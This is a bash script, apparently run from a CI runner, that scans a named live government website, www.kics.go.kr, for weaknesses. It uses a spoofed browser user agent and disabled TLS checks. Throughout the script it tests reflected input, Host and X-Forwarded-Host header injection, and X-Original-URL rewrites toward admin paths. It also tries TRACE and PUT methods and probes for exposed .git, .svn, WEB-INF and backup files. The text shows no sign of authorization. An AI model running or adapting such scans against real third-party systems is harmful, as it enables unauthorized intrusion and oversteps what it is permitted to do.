#!/bin/bash
# i1209 pass2: goal #1113 reflection vectors + goal #1114 security headers/cookies/probes
# Runs INSIDE github actions runner. Read-only (GET/OPTIONS/TRACE/HEAD + method-probe for PUT) on www.kics.go.kr
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
B="https://www.kics.go.kr"
OUT=p2.tsv; : > "$OUT"
RAW=raw.txt; : > "$RAW"
REQN=0

req(){
  local label="$1"; shift
  local hdr="h.txt"; local body="b.bin"
  REQN=$((REQN+1))
  curl -sS -m 20 -A "$UA" -k -D "$hdr" -o "$body" "$@" > w.txt 2>/dev/null
  local r; r=$(cat w.txt); [ -z "$r" ] && r="000|0"
  local code; code=$(printf '%s' "$r" | cut -d'|' -f1)
  local sz;   sz=$(printf '%s' "$r" | cut -d'|' -f2)
  local waf=""; grep -q 'WEB Firewall' "$body" 2>/dev/null && waf="WAF"
  local ref=""
  grep -q 'PROBEK' "$body" 2>/dev/null && ref="${ref}B"
  grep -q 'PROBEH' "$hdr" 2>/dev/null && ref="${ref}H"
  grep -q 'PROBEV' "$body" 2>/dev/null && ref="${ref}V"
  [ -z "$ref" ] && ref="no"
  local allow; allow=$(grep -i '^allow:' "$hdr" 2>/dev/null | head -1 | tr -d '\r')
  local loc; loc=$(grep -i '^location:' "$hdr" 2>/dev/null | head -1 | tr -d '\r')
  local b8; b8=$(sha256sum "$body" 2>/dev/null | cut -c1-8); [ -z "$b8" ] && b8=NA
  printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\n' "$label" "$code" "$sz" "$b8" "$ref" "$waf" "$allow" "$loc" >> "$OUT"
  echo "R|$label|$code|$sz|$ref|$waf"
  sleep 0.45
}

echo "===== B1 base snapshots ====="
req 'BASE-3k4B'   -w '%{http_code}|%{size_download}' "$B/3k4B"
req 'BASE-home'   -w '%{http_code}|%{size_download}' "$B/"
req 'BASE-adchk'  -w '%{http_code}|%{size_download}' "$B/adchk"
req 'BASE-portal' -w '%{http_code}|%{size_download}' "$B/portal/"
echo "===== B2 query vectors ====="
Q="?page=1&BoardID=1&Keyword=PROBEK&cd=1&grpId=1&url=http://example.com&returnUrl=.."
for P in "/3k4B" "/" "/adchk" "/portal/"; do
  req "Q-$P" -w '%{http_code}|%{size_download}' "$B$P$Q"
done
req 'Q-json-3k4B' -w '%{http_code}|%{size_download}' -H 'Accept: application/json' "$B/3k4B?page=1&BoardID=1&Keyword=PROBEK&cd=1&grpId=1"
req 'Q-range-3k4B' -w '%{http_code}|%{size_download}' -H 'Range: bytes=0-100' "$B/3k4B"
echo "===== B3 header vectors ====="
for P in "/3k4B" "/" "/adchk"; do
  req "XFH-$P" -w '%{http_code}|%{size_download}' -H 'X-Forwarded-Host: PROBEH.example.com' "$B$P"
  req "XFF-$P" -w '%{http_code}|%{size_download}' -H 'X-Forwarded-For: 1.2.3.4' "$B$P"
done
req 'XOU-3k4B' -w '%{http_code}|%{size_download}' -H 'X-Original-URL: /admin/probe' "$B/3k4B"
req 'XRW-3k4B' -w '%{http_code}|%{size_download}' -H 'X-Rewrite-URL: /admin/probe' "$B/3k4B"
req 'XOU-home' -w '%{http_code}|%{size_download}' -H 'X-Original-URL: /admin/probe' "$B/"
req 'XRW-home' -w '%{http_code}|%{size_download}' -H 'X-Rewrite-URL: /admin/probe' "$B/"
echo "===== B4 methods ====="
for M in OPTIONS TRACE PUT HEAD; do
  req "M-$M-3k4B" -X "$M" -w '%{http_code}|%{size_download}' "$B/3k4B"
done
req 'M-OPTIONS-home' -X OPTIONS -w '%{http_code}|%{size_download}' "$B/"
req 'M-TRACE-home'   -X TRACE   -w '%{http_code}|%{size_download}' "$B/"
echo "===== B5 host header ====="
for H in "www.kics.go.kr" "kics.go.kr" "inscpo.kr" "probe-random-host.invalid"; do
  req "HOST-$H" -w '%{http_code}|%{size_download}' -H "Host: $H" "$B/3k4B"
done
echo "===== B6 security headers / cookies detail ====="
for P in "/" "/adchk" "/3k4B" "/portal/"; do
  echo "---- HDRDUMP $P ----" >> "$RAW"
  curl -sS -m 20 -A "$UA" -k -D - -o /dev/null "$B$P" 2>&1 | tr -d '\r' >> "$RAW"
  REQN=$((REQN+1))
  sleep 0.45
done
echo "===== B7 exposure probes ====="
for P in "/.svn/entries" "/.DS_Store" "/WEB-INF/web.xml" "/sitemap.xml" "/favicon.ico" "/.git/HEAD" "/robots.txt"; do
  req "PROBE-$P" -w '%{http_code}|%{size_download}' "$B$P"
done
echo "===== B8 backup files ====="
for P in "/UiEnvironment.js.bak" "/UiEnvironment.js.old" "/UiEnvironment.js.zip" "/UiEnvironment.js" "/3k4B.bak" "/3k4B.zip"; do
  req "BAK-$P" -w '%{http_code}|%{size_download}' "$B$P"
done
echo "PASS2_TSV_BEGIN"
cat "$OUT"
echo "PASS2_RAW_BEGIN"
cat "$RAW"
echo "TOTAL_REQ=$REQN"
echo PASS2_DONE
